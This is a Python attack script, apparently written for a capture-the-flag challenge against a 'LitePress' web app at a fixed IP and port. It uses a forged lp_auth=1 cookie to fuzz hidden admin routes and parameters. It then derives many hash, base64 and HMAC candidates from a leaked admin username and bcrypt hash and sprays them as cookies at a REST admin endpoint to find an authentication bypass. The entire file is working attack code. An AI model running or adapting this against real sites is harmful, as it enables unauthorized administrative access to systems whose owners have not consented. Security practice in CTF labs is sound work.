# -*- coding: utf-8 -*-
"""lp_auth=1 gets the /admin dashboard. Now: (a) fuzz admin HTML sub-routes with the cookie,
(b) try token derivations as cookie values on the REST admin handlers."""
import requests, re, hashlib, base64, hmac, itertools

B = "http://110.42.47.164:32092"
def get(url, cookies=None, params=None, headers=None):
    for _ in range(3):
        try:
            return requests.get(url, cookies=cookies, params=params, headers=headers,
                                timeout=15, allow_redirects=False)
        except Exception:
            pass
    return None

CK = {"lp_auth": "1"}

print("=== A. /admin/<sub> with lp_auth=1 (base = dashboard len 22230)")
SUBS = ["", "options", "settings", "config", "configs", "flag", "system", "site", "general",
        "basic", "profile", "posts", "post", "comments", "tags", "users", "user", "admins",
        "export", "import", "backup", "log", "logs", "debug", "info", "status", "stats",
        "batch", "publish", "exclude", "tools", "about", "help", "api", "rest", "secret",
        "token", "key", "env", "db", "sql", "security", "theme", "theme_options",
        "index", "home", "dashboard", "panel", "console", "manage", "admin"]
seen = {}
for s in SUBS:
    p = "/admin" + ("/" + s if s else "")
    r = get(B + p, cookies=CK)
    if r is None:
        continue
    key = (r.status_code, len(r.content))
    t = re.search(r"<title>(.*?)</title>", r.text)
    logged_out = "请先" in r.text
    dash = "仪表盘" in r.text
    mark = "DASH" if dash else ("OUT" if logged_out else "OTHER")
    if key not in seen:
        seen[key] = []
    seen[key].append(s or "<root>")
    print("  %-26s %s len=%-6d %-6s %s" % (p, r.status_code, len(r.content), mark,
                                           t.group(1) if t else ""))

print("\n=== A2. /admin?param=value variations")
PARAMS = ["action", "do", "op", "page", "tab", "view", "section", "p", "m", "mode", "area",
          "panel", "what", "show", "sub", "type", "name", "file", "opt", "options"]
VALS = ["1", "options", "config", "flag", "settings", "site", "dashboard"]
best = {}
for pn in PARAMS:
    for v in VALS:
        r = get(B + "/admin", cookies=CK, params={pn: v})
        if r is None:
            continue
        sig = (r.status_code, len(r.content))
        best.setdefault(sig, []).append("%s=%s" % (pn, v))
for sig, lst in sorted(best.items(), key=lambda kv: -kv[0][1]):
    print("  %s -> %d variants, e.g. %s" % (sig, len(lst), lst[:4]))

print("\n=== B. token derivations as cookie values on /admin/stats")
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
BODY = HASH[7:]
base_h = hashlib.sha256(HASH.encode()).hexdigest()

cands = {}
def add(tag, val):
    if isinstance(val, bytes):
        val = val.decode("latin1")
    cands[tag] = val

for name, src in [("hash", HASH), ("body", BODY), ("user", USER), ("salt", HASH[7:29])]:
    b = src.encode()
    for algo in ["md5", "sha1", "sha256", "sha512"]:
        add("%s_%s" % (name, algo), hashlib.new(algo, b).hexdigest())
    add("%s_b64" % name, base64.b64encode(b))
    add("%s_b64url" % name, base64.urlsafe_b64encode(b).decode().rstrip("="))
combos = {
    "u.h": USER + HASH, "u:h": USER + ":" + HASH, "u|h": USER + "|" + HASH,
    "h.u": HASH + USER, "h:u": HASH + ":" + USER,
    "u.b": USER + BODY, "u.b.hash": USER + BODY,
}
for tag, src in combos.items():
    for algo in ["md5", "sha1", "sha256"]:
        add("%s_%s" % (tag, algo), hashlib.new(algo, src.encode()).hexdigest())
for key in ["litepress", "LitePress", "lp", "isctf", "ISCTF", "blueshark", USER, "admin", "secret"]:
    for msg in [USER, HASH, BODY, USER + HASH]:
        for algo in ["md5", "sha1", "sha256"]:
            add("hmac_%s_%s_%s" % (key, algo, msg[:4]), hmac.new(key.encode(), msg.encode(), algo).hexdigest())

COOKIE_NAMES = ["lp_token", "lp_auth", "lp_session", "lp_sig", "lp_key", "lp_credential",
                "litepress_token", "token", "auth", "session", "lp_admin_token", "lp_pass"]
print("  candidates: %d, cookie names: %d -> %d requests" % (len(cands), len(COOKIE_NAMES),
                                                             len(cands) * len(COOKIE_NAMES)))
hits = 0
for cn in COOKIE_NAMES:
    for tag, val in cands.items():
        r = get(B + "/lp-json/lp/v2/admin/stats", cookies={cn: val})
        if r is None:
            continue
        if r.status_code != 403:
            hits += 1
            print("  *** HIT %s=%s(%s) -> %s %r" % (cn, tag, val[:24], r.status_code, r.text[:300]))
print("  hits=%d" % hits)
